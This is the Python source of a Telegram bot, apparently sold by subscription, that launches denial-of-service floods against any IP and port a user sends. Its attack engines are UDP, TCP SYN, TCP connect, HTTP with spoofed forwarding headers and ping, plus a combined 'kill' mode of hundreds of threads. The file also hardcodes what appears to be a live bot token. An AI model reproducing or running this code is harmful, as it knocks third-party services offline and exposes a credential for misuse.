#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
╔══════════════════════════════════════════════════════════════╗
║   💀 ALPHA BECK - CYBER STORM BOT                          ║
║   Developer: آسر الصياد @gg0g00                             ║
║   Version: 1.0.0 - Koyeb Deploy                            ║
╚══════════════════════════════════════════════════════════════╝
"""
import socket, threading, time, random, os, sys, json, subprocess
from datetime import datetime, timedelta
from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup
from telegram.ext import Application, CommandHandler, CallbackQueryHandler, ContextTypes, MessageHandler, filters
from http.server import HTTPServer, BaseHTTPRequestHandler
import warnings
warnings.filterwarnings("ignore")

# ═══════════════════ الإعدادات ═══════════════════
TOKEN = "8461872257:AAHt9Y2c3eD3Axf5bWELdWThnE6Ox1aZxvU"
DEVELOPER_ID = "7461197409"
DEVELOPER_USERNAME = "gg0g00"
DEVELOPER_NAME = "آسر الصياد"
BOT_NAME = "Alpha Beck"
BOT_VERSION = "v1.0.0"
DATA_FILE = "data.json"
PORT = int(os.environ.get("PORT", 8000))

# ═══════════════════ قاعدة البيانات ═══════════════════
DEFAULT_DATA = {
    "admins": [DEVELOPER_ID],
    "users": {},
    "backup_bots": {},
    "protected": False,
    "stats": {"total_attacks": 0}
}

def load_db():
    if os.path.exists(DATA_FILE):
        with open(DATA_FILE, 'r', encoding='utf-8') as f:
            data = json.load(f)
            for k, v in DEFAULT_DATA.items():
                if k not in data: data[k] = v
            return data
    return DEFAULT_DATA.copy()

def save_db():
    with open(DATA_FILE, 'w', encoding='utf-8') as f:
        json.dump(db, f, indent=4, ensure_ascii=False)

db = load_db()

def is_dev(uid): return str(uid) == DEVELOPER_ID
def is_admin(uid): return str(uid) in db["admins"]
def is_subscriber(uid):
    uid = str(uid)
    if uid in db["users"]:
        try: return datetime.fromisoformat(db["users"][uid]["expiry"]) > datetime.now()
        except: pass
    return False
def is_auth(uid): return is_dev(uid) or is_admin(uid) or is_subscriber(uid)

# ═══════════════════ حالة الهجوم ═══════════════════
class AttackState:
    def __init__(self):
        self.running = False; self.ip = ""; self.port = 0
        self.type = ""; self.start = 0; self.packets = 0
        self.lock = threading.Lock()

atk = AttackState()

PAYLOADS = []
for s in [65500, 32768, 16384, 8192, 4096, 2048, 1024]:
    PAYLOADS.append(os.urandom(s))
    PAYLOADS.append(b'\xFF' * s)
    PAYLOADS.append(b'\x00' * s)

# ═══════════════════ محركات الهجوم ═══════════════════
def udp_flood(ip, port):
    while atk.running:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            s.setsockopt(socket.SOL_SOCKET, socket.SO_SNDBUF, 1024*1024*8)
            s.settimeout(0.01)
            for _ in range(500):
                if not atk.running: break
                s.sendto(random.choice(PAYLOADS), (ip, port))
                with atk.lock: atk.packets += 1
            s.close()
        except: pass

def tcp_syn(ip, port):
    while atk.running:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            s.settimeout(0.1); s.setblocking(0)
            s.connect_ex((ip, port))
            with atk.lock: atk.packets += 1
            s.close()
        except: pass

def tcp_connect(ip, port):
    while atk.running:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            s.settimeout(0.3)
            if s.connect_ex((ip, port)) == 0:
                s.send(os.urandom(random.randint(1024, 65536)))
                with atk.lock: atk.packets += 1
            s.close()
        except: pass

def http_flood(ip, port):
    import urllib.request
    url = f"http://{ip}:{port}"
    if port in [443, 8443]: url = f"https://{ip}:{port}"
    while atk.running:
        try:
            req = urllib.request.Request(url, headers={
                'User-Agent': 'Mozilla/5.0',
                'X-Forwarded-For': f"{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}"
            })
            urllib.request.urlopen(req, timeout=0.5)
            with atk.lock: atk.packets += 1
        except: pass

def ping_flood(ip):
    while atk.running:
        try:
            subprocess.Popen(['ping', '-c', '200', '-s', '65500', '-q', ip],
                stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            with atk.lock: atk.packets += 200
            time.sleep(0.05)
        except: pass

def launch(ip, port, atype, duration):
    atk.running = True; atk.ip = ip; atk.port = port; atk.type = atype
    atk.start = time.time(); atk.packets = 0
    
    configs = {
        "udp": (udp_flood, 100), "tcp": (tcp_syn, 200),
        "connect": (tcp_connect, 100), "http": (http_flood, 120),
        "ping": (ping_flood, 40),
    }
    
    threads = []
    
    if atype == "kill":
        for _ in range(60): t = threading.Thread(target=udp_flood, args=(ip, port)); t.daemon = True; t.start(); threads.append(t)
        for _ in range(100): t = threading.Thread(target=tcp_syn, args=(ip, port)); t.daemon = True; t.start(); threads.append(t)
        for _ in range(60): t = threading.Thread(target=tcp_connect, args=(ip, port)); t.daemon = True; t.start(); threads.append(t)
        for _ in range(80): t = threading.Thread(target=http_flood, args=(ip, port)); t.daemon = True; t.start(); threads.append(t)
        for _ in range(20): t = threading.Thread(target=ping_flood, args=(ip,)); t.daemon = True; t.start(); threads.append(t)
    elif atype in configs:
        func, count = configs[atype]
        for _ in range(count):
            t = threading.Thread(target=func, args=(ip, port) if atype != "ping" else (ip,))
            t.daemon = True; t.start(); threads.append(t)
    else:
        for _ in range(100): t = threading.Thread(target=udp_flood, args=(ip, port)); t.daemon = True; t.start(); threads.append(t)
    
    def stopper():
        time.sleep(duration)
        atk.running = False
    threading.Thread(target=stopper, daemon=True).start()
    
    return len(threads)

# ═══════════════════ لوحات المفاتيح ═══════════════════
def main_kb():
    return InlineKeyboardMarkup([
        [InlineKeyboardButton("💀 هجوم", callback_data="attack_panel"), InlineKeyboardButton("📊 الحالة", callback_data="status")],
        [InlineKeyboardButton("👥 الحساب", callback_data="account"), InlineKeyboardButton("ℹ️ معلومات", callback_data="info")],
        [InlineKeyboardButton("🛠️ أوامر", callback_data="commands"), InlineKeyboardButton("⛔ إيقاف", callback_data="stop_btn")],
    ])

def attack_kb():
    return InlineKeyboardMarkup([
        [InlineKeyboardButton("💀 KILL", callback_data="atk_kill"), InlineKeyboardButton("🌊 UDP", callback_data="atk_udp")],
        [InlineKeyboardButton("⚡ TCP", callback_data="atk_tcp"), InlineKeyboardButton("🔗 CONNECT", callback_data="atk_connect")],
        [InlineKeyboardButton("🔥 HTTP", callback_data="atk_http"), InlineKeyboardButton("📡 PING", callback_data="atk_ping")],
        [InlineKeyboardButton("🔙 رجوع", callback_data="main_menu")],
    ])

def admin_kb():
    return InlineKeyboardMarkup([
        [InlineKeyboardButton("👤 إضافة مشترك", callback_data="admin_adduser"), InlineKeyboardButton("🗑️ حذف مشترك", callback_data="admin_deluser")],
        [InlineKeyboardButton("⭐ إضافة مطور", callback_data="admin_addadmin"), InlineKeyboardButton("❌ حذف مطور", callback_data="admin_deladmin")],
        [InlineKeyboardButton("🛡️ حماية", callback_data="admin_protect"), InlineKeyboardButton("🔓 فك حماية", callback_data="admin_unprotect")],
        [InlineKeyboardButton("💾 نسخ احتياطي", callback_data="admin_backup"), InlineKeyboardButton("📋 المشتركين", callback_data="admin_list")],
        [InlineKeyboardButton("🔙 رجوع", callback_data="main_menu")],
    ])

# ═══════════════════ أوامر البوت ═══════════════════

async def start_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    msg = update.message
    if not msg: return
    uid = str(update.effective_user.id)
    user = update.effective_user
    
    if db.get("protected") and not is_auth(uid):
        await msg.reply_text("🛡️ *البوت في وضع الحماية*", parse_mode='Markdown')
        return
    
    if not is_auth(uid):
        await msg.reply_text(
            f"🚫 *غير مصرح*\n\n👨‍💻 *المطور:* {DEVELOPER_NAME}\n📧 @{DEVELOPER_USERNAME}",
            parse_mode='Markdown'
        )
        return
    
    role = "👑 مطور" if is_dev(uid) else ("⭐ مشرف" if is_admin(uid) else "🔸 مشترك")
    
    txt = f"*💀 {BOT_NAME}*\n*{BOT_VERSION}*\n═══════════════════\n\n"
    txt += f"👤 *{user.first_name}*\n🆔 `{uid}`\n🔰 {role}\n\n"
    txt += f"👨‍💻 *Dev:* {DEVELOPER_NAME}\n📧 @{DEVELOPER_USERNAME}\n\n"
    txt += f"📝 *للهجوم:* أرسل:\n`IP PORT المدة النوع`\n\n"
    txt += f"*مثال:*\n`91.108.9.150 32001 60 udp`"
    
    await msg.reply_text(txt, parse_mode='Markdown', reply_markup=main_kb())

async def attack_msg(update: Update, context: ContextTypes.DEFAULT_TYPE):
    msg = update.message
    if not msg: return
    uid = str(update.effective_user.id)
    if not is_auth(uid): return
    
    text = msg.text.strip()
    parts = text.split()
    if len(parts) < 3: return
    
    try:
        ip = parts[0]; port = int(parts[1]); duration = int(parts[2])
        atype = parts[3].lower() if len(parts) >= 4 else "kill"
        if atype not in ["udp","tcp","connect","http","ping","kill"]: return
        
        if atk.running:
            await msg.reply_text("⚠️ *هجوم قيد التشغيل!*", parse_mode='Markdown')
            return
        
        n = launch(ip, port, atype, duration)
        db["stats"]["total_attacks"] += 1; save_db()
        
        names = {"udp":"🌊 UDP","tcp":"⚡ TCP","connect":"🔗 CONNECT","http":"🔥 HTTP","ping":"📡 PING","kill":"💀 KILL"}
        
        await msg.reply_text(
            f"{names[atype]} *بدأ!*\n\n🎯 `{ip}:{port}`\n⏱️ `{duration}` ث\n🧵 `{n}` خيط\n\n💀 *جاري الهجوم...*",
            parse_mode='Markdown'
        )
    except: pass

async def stop_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    msg = update.message
    if not msg: return
    if atk.running:
        e = int(time.time() - atk.start); r = atk.packets // max(1, e)
        atk.running = False
        await msg.reply_text(f"⛔ *إيقاف*\n⏱️ `{e}` ث\n📊 `{atk.packets:,}`\n🚀 `{r:,}`/ث", parse_mode='Markdown')
    else:
        await msg.reply_text("ℹ️ لا يوجد هجوم", parse_mode='Markdown')

async def status_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    msg = update.message
    if not msg: return
    if atk.running:
        e = int(time.time() - atk.start); r = atk.packets // max(1, e)
        await msg.reply_text(f"📊 🟢 `{atk.ip}:{atk.port}`\n⚡ `{atk.type.upper()}`\n⏱️ `{e}`ث | 📊 `{atk.packets:,}`\n🚀 `{r:,}`/ث", parse_mode='Markdown')
    else:
        await msg.reply_text(f"🔴 لا يوجد هجوم\n📊 الهجمات: `{db['stats']['total_attacks']}`", parse_mode='Markdown')

async def admin_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    msg = update.message
    if not msg: return
    if not is_admin(str(update.effective_user.id)):
        await msg.reply_text("🚫", parse_mode='Markdown'); return
    await msg.reply_text("*🛠️ لوحة التحكم*", parse_mode='Markdown', reply_markup=admin_kb())

async def admin_msg(update: Update, context: ContextTypes.DEFAULT_TYPE):
    msg = update.message
    if not msg: return
    action = context.user_data.get("admin_action")
    if not action: return
    
    text = msg.text.strip()
    uid = str(update.effective_user.id)
    
    if action == "adduser" and is_admin(uid):
        try:
            parts = text.split(); target, days = parts[0], int(parts[1])
            db["users"][target] = {"expiry": (datetime.now() + timedelta(days=days)).isoformat()}
            save_db()
            await msg.reply_text(f"✅ `{target}` *{days} يوم*", parse_mode='Markdown')
        except: await msg.reply_text("❌ `ID أيام`", parse_mode='Markdown')
        context.user_data["admin_action"] = None
    
    elif action == "deluser" and is_admin(uid):
        target = text.strip()
        if target in db["users"]: del db["users"][target]; save_db(); await msg.reply_text(f"✅ `{target}`", parse_mode='Markdown')
        else: await msg.reply_text("❌", parse_mode='Markdown')
        context.user_data["admin_action"] = None
    
    elif action == "addadmin" and is_dev(uid):
        target = text.strip()
        if target not in db["admins"]: db["admins"].append(target); save_db(); await msg.reply_text(f"✅ `{target}`", parse_mode='Markdown')
        else: await msg.reply_text("ℹ️ موجود", parse_mode='Markdown')
        context.user_data["admin_action"] = None
    
    elif action == "deladmin" and is_dev(uid):
        target = text.strip()
        if target in db["admins"] and target != DEVELOPER_ID: db["admins"].remove(target); save_db(); await msg.reply_text(f"✅ `{target}`", parse_mode='Markdown')
        else: await msg.reply_text("❌", parse_mode='Markdown')
        context.user_data["admin_action"] = None
    
    elif action == "backup" and is_admin(uid):
        if text.lower() == "list":
            if not db["backup_bots"]: await msg.reply_text("📭", parse_mode='Markdown')
            else:
                txt = "*💾 النسخ:*\n\n"
                for tok in db["backup_bots"]: txt += f"• `{tok[:15]}...`\n"
                await msg.reply_text(txt, parse_mode='Markdown')
        elif text.startswith("del "):
            tok = text[4:].strip()
            if tok in db["backup_bots"]: del db["backup_bots"][tok]; save_db(); await msg.reply_text("✅", parse_mode='Markdown')
            else: await msg.reply_text("❌", parse_mode='Markdown')
        else:
            db["backup_bots"][text] = {"added_by": uid, "added_at": datetime.now().isoformat(), "name": "Backup"}
            save_db()
            await msg.reply_text("✅ *تمت الإضافة*", parse_mode='Markdown')
        context.user_data["admin_action"] = None

# ═══════════════════ أزرار ═══════════════════
async def btn_handler(update: Update, context: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query
    await q.answer()
    d = q.data
    m = q.message
    if not m: return
    uid = str(q.from_user.id)
    if not is_auth(uid): return
    
    if d == "main_menu": await start_cmd(update, context)
    
    elif d == "attack_panel":
        await q.edit_message_text("*💀 لوحة الهجوم*\n\nاختر النوع ثم أرسل:\n`IP PORT المدة النوع`\n\n*مثال:*\n`91.108.9.150 32001 60 udp`", parse_mode='Markdown', reply_markup=attack_kb())
    
    elif d.startswith("atk_"):
        atype = d.replace("atk_", "")
        names = {"kill":"💀 KILL","udp":"🌊 UDP","tcp":"⚡ TCP","connect":"🔗 CONNECT","http":"🔥 HTTP","ping":"📡 PING"}
        await q.edit_message_text(f"*{names[atype]}*\n\nأرسل:\n`IP PORT المدة {atype}`\n\n*مثال:*\n`91.108.9.150 32001 60 {atype}`", parse_mode='Markdown',
            reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("🔙", callback_data="attack_panel")]]))
    
    elif d == "status":
        if atk.running:
            e = int(time.time() - atk.start); r = atk.packets // max(1, e)
            await q.edit_message_text(f"📊 🟢 `{atk.ip}:{atk.port}`\n⚡ `{atk.type.upper()}`\n⏱️ `{e}`ث | 📊 `{atk.packets:,}`\n🚀 `{r:,}`/ث", parse_mode='Markdown',
                reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("⛔", callback_data="stop_btn"), InlineKeyboardButton("🔄", callback_data="status")]]))
        else: await q.edit_message_text("🔴 لا يوجد هجوم", parse_mode='Markdown')
    
    elif d == "stop_btn":
        if atk.running: e = int(time.time() - atk.start); atk.running = False; await q.edit_message_text(f"⛔ `{e}`ث", parse_mode='Markdown')
        else: await q.edit_message_text("ℹ️ لا يوجد", parse_mode='Markdown')
    
    elif d == "account":
        role = "👑 مطور" if is_dev(uid) else ("⭐ مشرف" if is_admin(uid) else "🔸 مشترك")
        txt = f"👤 *حسابك*\n🆔 `{uid}`\n🔰 {role}"
        if is_subscriber(uid):
            try:
                exp = datetime.fromisoformat(db["users"][uid]["expiry"]); rem = max(0, (exp - datetime.now()).days)
            except: rem = 0
            txt += f"\n📅 متبقي: `{rem}` يوم"
        await q.edit_message_text(txt, parse_mode='Markdown',
            reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("🔙", callback_data="main_menu")]]))
    
    elif d == "info":
        await q.edit_message_text(
            f"*💀 {BOT_NAME}*\n*{BOT_VERSION}*\n\n👨‍💻 {DEVELOPER_NAME}\n📧 @{DEVELOPER_USERNAME}\n\n📊 الهجمات: `{db['stats']['total_attacks']}`\n👥 المشتركين: `{len(db['users'])}`\n⭐ المطورين: `{len(db['admins'])}`\n💾 النسخ: `{len(db['backup_bots'])}`",
            parse_mode='Markdown',
            reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("🔙", callback_data="main_menu")]]))
    
    elif d == "commands":
        await q.edit_message_text("*📖 الأوامر*\n\n`IP PORT المدة النوع` - هجوم\n/stop - إيقاف\n/status - حالة\n/admin - لوحة التحكم\n\n*الأنواع:* `udp` `tcp` `connect` `http` `ping` `kill`", parse_mode='Markdown',
            reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("🔙", callback_data="main_menu")]]))
    
    elif d == "admin_adduser" and is_admin(uid):
        context.user_data["admin_action"] = "adduser"
        await q.edit_message_text("*👤 إضافة مشترك*\n\nأرسل:\n`ID عدد_الأيام`", parse_mode='Markdown')
    
    elif d == "admin_deluser" and is_admin(uid):
        context.user_data["admin_action"] = "deluser"
        await q.edit_message_text("*🗑️ حذف مشترك*\n\nأرسل:\n`ID`", parse_mode='Markdown')
    
    elif d == "admin_addadmin" and is_dev(uid):
        context.user_data["admin_action"] = "addadmin"
        await q.edit_message_text("*⭐ إضافة مطور*\n\nأرسل:\n`ID`", parse_mode='Markdown')
    
    elif d == "admin_deladmin" and is_dev(uid):
        context.user_data["admin_action"] = "deladmin"
        await q.edit_message_text("*❌ حذف مطور*\n\nأرسل:\n`ID`", parse_mode='Markdown')
    
    elif d == "admin_protect" and is_admin(uid):
        db["protected"] = True; save_db()
        await q.edit_message_text("🛡️ *تم تفعيل الحماية*", parse_mode='Markdown')
    
    elif d == "admin_unprotect" and is_admin(uid):
        db["protected"] = False; save_db()
        await q.edit_message_text("🔓 *تم فك الحماية*", parse_mode='Markdown')
    
    elif d == "admin_backup" and is_admin(uid):
        context.user_data["admin_action"] = "backup"
        await q.edit_message_text("*💾 نسخ احتياطي*\n\nأرسل توكن البوت:\n`TOKEN`\n\nأو:\n`list` للعرض\n`del TOKEN` للحذف", parse_mode='Markdown')
    
    elif d == "admin_list" and is_admin(uid):
        txt = "*📋 القوائم*\n\n"
        txt += f"👑 *المطور:* {DEVELOPER_NAME}\n\n⭐ *المطورين:*\n"
        for a in db["admins"]: txt += f"• `{a}`\n"
        txt += "\n🔸 *المشتركين:*\n"
        for u, i in db["users"].items():
            try: rem = max(0, (datetime.fromisoformat(i['expiry']) - datetime.now()).days)
            except: rem = 0
            txt += f"• `{u}` → `{rem}` يوم\n"
        txt += "\n💾 *النسخ الاحتياطية:*\n"
        for tok in db["backup_bots"]: txt += f"• `{tok[:10]}...`\n"
        await q.edit_message_text(txt, parse_mode='Markdown')

# ═══════════════════ Web Server لـ Koyeb ═══════════════════
class HealthHandler(BaseHTTPRequestHandler):
    def do_GET(self):
        self.send_response(200)
        self.end_headers()
        self.wfile.write(b'Alpha Beck Bot is Running!')
    
    def log_message(self, format, *args):
        pass  # تعطيل اللوقات

def run_web_server():
    server = HTTPServer(('0.0.0.0', PORT), HealthHandler)
    print(f"✅ Web Server: Port {PORT}")
    server.serve_forever()

# ═══════════════════ تشغيل ═══════════════════
def main():
    print(f"""
╔══════════════════════════════════════════╗
║   💀 {BOT_NAME} - {BOT_VERSION}
║   Dev: {DEVELOPER_NAME}
║   Server: Koyeb Ready
║   Port: {PORT}
╚══════════════════════════════════════════╝
    """)
    
    # تشغيل Web Server في خيط منفصل
    threading.Thread(target=run_web_server, daemon=True).start()
    
    # تشغيل البوت
    app = Application.builder().token(TOKEN).build()
    app.add_handler(CommandHandler("start", start_cmd))
    app.add_handler(CommandHandler("stop", stop_cmd))
    app.add_handler(CommandHandler("status", status_cmd))
    app.add_handler(CommandHandler("admin", admin_cmd))
    app.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, attack_msg), group=0)
    app.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, admin_msg), group=1)
    app.add_handler(CallbackQueryHandler(btn_handler))
    
    print("✅ البوت يعمل...")
    app.run_polling(allowed_updates=Update.ALL_TYPES)

if __name__ == "__main__":
    main()